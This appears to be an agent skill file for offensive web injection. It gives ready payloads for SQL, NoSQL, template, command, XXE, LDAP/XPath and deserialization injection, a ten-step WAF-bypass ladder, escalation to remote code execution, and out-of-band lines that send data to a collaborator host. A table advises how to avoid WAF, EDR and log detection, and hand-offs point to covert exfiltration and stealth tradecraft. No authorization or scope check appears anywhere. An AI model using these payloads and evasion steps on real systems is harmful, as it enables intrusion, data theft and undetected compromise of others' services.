---
name: s3x-injection-mastery
description: Payload craft and a ten-step WAF-bypass ladder for SQLi (union, blind, OOB), NoSQL, SSTI, command injection, XXE, LDAP/XPath and deserialization, plus escalation to RCE. Use once a parameter is proven parse-influenced and the trivial payload is blocked or blind. Skip pure reflection, which is s3x-client-side-exploitation.
version: 1.0.0
author: Masriyan (sudo3rs)
license: MIT
tags: [sqli, nosql, ssti, xxe, rce, waf-bypass, payloads, deserialization]
---

# 💉 Injection Mastery & WAF Bypass

> One character of parser difference is a shell. Find the parser, not the payload.

## When to use

- A parameter changes server behaviour beyond string echo (error, timing, type, order).
- The obvious `'`, `{{7*7}}`, `;id` is filtered and you need encodings, context
  breaks or protocol escapes.

Split out: client-side sinks → `s3x-client-side-exploitation`; HTTP-level →
`s3x-http-desync-cache`.

## Preconditions

- A parameter already proven parse-influenced (error, type change, timing).
- A collaborator domain for out-of-band confirmation.
- The target's backend family identified (error text, driver behaviour, banner).
- Rate budget: blind timing tests are the most expensive thing here.

## Rule zero — identify before you inject

Answer these before sending anything clever:

1. **Context**: quoted string, numeric, `LIKE`, `IN ()`, JSON value, XML node,
   template expression, header, filename, eval'd config?
2. **Backend**: error text, driver behaviour, `Time` on `SLEEP`, header casing,
   version banners.
3. **Transport tolerance**: does the WAF decode once, twice, or not at all? Does
   the app double-decode? Is the body JSON, form, multipart, or GraphQL?

Only the combination of answers selects a payload family.

## SQL injection

### Detection ladder (cheapest first)

```
'  -> error / 500 / body delta
' AND 1=1-- -   vs  ' AND 1=2-- -
') OR 1=1-- -
%' AND '1'='1
1 AND SLEEP(3)          # MySQL/MariaDB
1;SELECT pg_sleep(3)    # PostgreSQL
1 WAITFOR DELAY '0:0:3' # MSSQL
```

Blind confirmation must control for cache and jitter: send the false-condition
payload twice, then the true one, compare `time_total` with 3 repeats.

### Union

```bash
# column count, robust against error suppression
' ORDER BY 1-- -   ... increment until error
' UNION SELECT NULL,NULL,NULL-- -
# type probing per column, then data
' UNION SELECT 1,@@version,3-- -
```

Match column count to the *reflected* count, keep `NULL`s where unused, and
`CONCAT_WS(0x3a, ...)` on MySQL to fit several values in one column.

### WAF bypass ladder

1. **Case and whitespace**: `SeLeCt`, `/**/`, `%09`, `%0a`, `+`
2. **Comment tricks**: `/*!50000SELECT*/`, `-- -`, `#`, `;%00`
3. **Keyword split**: `SEL/**/ECT`, `UN/**/ION`
4. **Operator swap**: `AND`→`&&`, `=`→`LIKE`/`BETWEEN`/`IN`, `OR 1=1`→`||1`
5. **Quote swap**: `'`→`0x27`, `"`→`0x22`, `CHAR(39)`, `%27` when the app decodes
6. **Encoding layers**: double URL, unicode (`%u0027` for IIS), overlong UTF-8
   (`%c0%a7`), HTTP parameter pollution (send the param twice, different values)
7. **Function equivalents**: `SUBSTRING`→`MID`/`RIGHT`, `SLEEP`→`BENCHMARK`/heavy
   query, `@@version`→`VERSION()`, `information_schema`→`mysql.innodb_table_stats`
8. **COLLATE / charset**: `COLLATE Latin1_General_CI_AI` dodges case rules
9. **JSON/array syntax**: `?id[]=1'` (PHP array), `{"id":{"$ne":1}}`
10. **Chunked body split** so the keyword never appears whole in one packet —
    see `s3x-http-desync-cache`.

### Out-of-band (blind, no time budget)

```sql
-- MSSQL
'; EXEC master..xp_dirtree '\\<collab>\a'-- -
-- Oracle
' UNION SELECT UTL_HTTP.REQUEST('http://<collab>/x') FROM dual-- -
-- MySQL (needs FILE priv)
' UNION SELECT LOAD_FILE('\\\\<collab>\\x')-- -
-- PostgreSQL (needs ext)
'; COPY (SELECT '') TO PROGRAM 'curl http://<collab>/x'-- -
```

### Escalation to RCE

- MySQL: `INTO OUTFILE` into webroot (needs `secure_file_priv`), `LOAD_FILE` for reads.
- MSSQL: `xp_cmdshell` (re-enable via `sp_configure`), `sp_OACreate`,
  `xp_dirtree` for NTLM capture.
- PostgreSQL: `COPY ... TO PROGRAM`, `lo_import`/`lo_export`, `pg_read_file`.
- Oracle: `UTL_FILE`, Java stored procs.

## NoSQL

```bash
# MongoDB operator injection in JSON
{"user":"admin","pass":{"$ne":null}}
{"user":{"$regex":"^a"},"pass":{"$ne":"x"}}
# URL-encoded PHP style
user[$ne]=x&pass[$ne]=y
user[$regex]=^adm&pass[$ne]=x
# $where JS execution (older servers)
{"$where":"sleep(3000)"}
```

Also: `$exists`, `$gt:""`, `$in:[...]`, and array injection on `sort`/`limit`
for index-based blind extraction.

## SSTI

Fingerprint first with the arithmetic polyglot, then walk engine-specific chains:

```
{{7*7}} ${7*7} #{7*7} <%= 7*7 %> {7*7} @(7*7)
```

| Engine | Read | RCE |
|--------|------|-----|
| Jinja2 | `{{config}}`, `{{''.__class__.__mro__}}` | `{{''.__class__.__mro__[1].__subclasses__()}}` → `os.popen` |
| Twig | `{{_self.env.registerUndefinedFilterCallback('exec')}}` | `{{_self.env.getFilter('id')}}` |
| Freemarker | `<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}` | same |
| Velocity | `$class.inspect("java.lang.Runtime")` | `$class.inspect("java.lang.Runtime").type.getRuntime().exec("id")` |
| ERB | `<%= \`id\` %>` | same |
| Smarty | `{$smarty.version}`, `{php}` | `{system('id')}` |

Filtered? Use `attr`, `[]` indexing without dots, `|join`, string concatenation,
and `{% set %}` to build the class name in pieces.

## Command injection

```bash
;id |id `id` $(id) ${IFS}id %0aid & id && id || id
# blind
;sleep 5 ;ping -c 3 <collab>
# no-space, no-slash
${IFS}id;cat${IFS}/etc/passwd
# argument injection (the service has no shell)
curl --output /var/www/x https://collab/x
git clone --upload-pack='id' ssh://x
```

Language-specific check: PowerShell (`;`, `|`, `$(...)`, `&`), Windows CMD (`&`, `&&`).
Argument injection is the underrated path — `--config`, `--proxy`, `-o` on any
tool the app shells into (ffmpeg, imagemagick, rsync, unzip, tar, git).

## XXE

```xml
<!-- classic -->
<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>
<!-- blind OOB -->
<!DOCTYPE r [<!ENTITY % p SYSTEM "http://<collab>/e.dtd"> %p;]>
<!-- e.dtd -->
<!ENTITY % f SYSTEM "file:///etc/passwd"><!ENTITY % e "<!ENTITY &#37; send SYSTEM 'http://<collab>/?d=%f;'>">
```

Also: `php://filter` in the entity for base64 source reads, `expect://id` for RCE,
parameter entities for `docx`/`svg`/`soap`. Filtered `DOCTYPE`? Try UTF-16 body,
or `XInclude` (`<xi:include href="file:///etc/passwd" parse="text"/>`) when
`DOCTYPE` is stripped.

## Deserialization

- **Java**: `ysoserial` gadget chains, `URLDNS` for detection (no libs needed),
  then a real chain per library found in recon. Header `Content-Type: application/x-java-serialized-object`,
  cookies (`JSESSIONID`? no — `viewstate`-like params), `rO0AB` base64 magic.
- **PHP**: `O:8:"stdClass":0:{}`, `phar://` deserialization via any file function.
- **Python**: pickle `gASV...`, `yaml.load` with `!!python/object/apply:os.system`.
- **.NET**: `__VIEWSTATE` with known machine keys, `TypeConfuseDelegate`,
  `BinaryFormatter`.
- **Node**: `_$$ND_FUNC$$_function(){}()` in `node-serialize`.

Detect before exploiting: base64 that decodes to `rO0AB`/`gASV`/`O:` and 4-byte
length prefixes are the tells.

## LDAP / XPath

```
*)(uid=*))(|(uid=*        # LDAP auth bypass
admin)(&(password=*))     # password unknown
' or '1'='1              # XPath
' or 1=1 or ''='
```

## Telemetry map

| Class | Artifact | Blending |
|-------|----------|----------|
| SQLi | WAF rules, DB slow-log | comments inside keywords, low rate |
| Blind timing | repeated identical request with delay | 3 repeats max, stagger 2 s |
| SSTI/RCE | process spawn on host (EDR) | `sleep`/`id` first, not `curl` |
| XXE | egress from app server | one canary, unique subdomain |
| Deserialization | error stacks, GC pressure | start with `URLDNS` (no egress body) |

## Failure modes

- **Everything 500s** — you are past the WAF and breaking the app; reduce to a
  known-good payload and change one token at a time.
- **Timing never stable** — CDN caching a GET: add a cache buster or use POST.
- **`'` reflected but no error** — parameter may be re-parsed by a different
  layer; check for JSON re-encoding downstream.
- **OOB never fires** — egress may be allowlisted; test your collaborator against
  a known-open port (80/443) and a plain IP.

## Checklist

- [ ] Context and backend identified and recorded
- [ ] Cheapest detection payload sent before anything exotic
- [ ] False-positive control runs included for every blind claim
- [ ] Bypass ladder exhausted before declaring "filtered"
- [ ] Impact proven to the deepest reachable layer (read → write → exec)
- [ ] Payloads stored verbatim with the request they belong to

## Handoff

→ `s3x-covert-exfil` (data), `s3x-windows-stealth-tradecraft` /
`s3x-linux-post-exploitation` (post-RCE), `s3x-report-deliverable`.
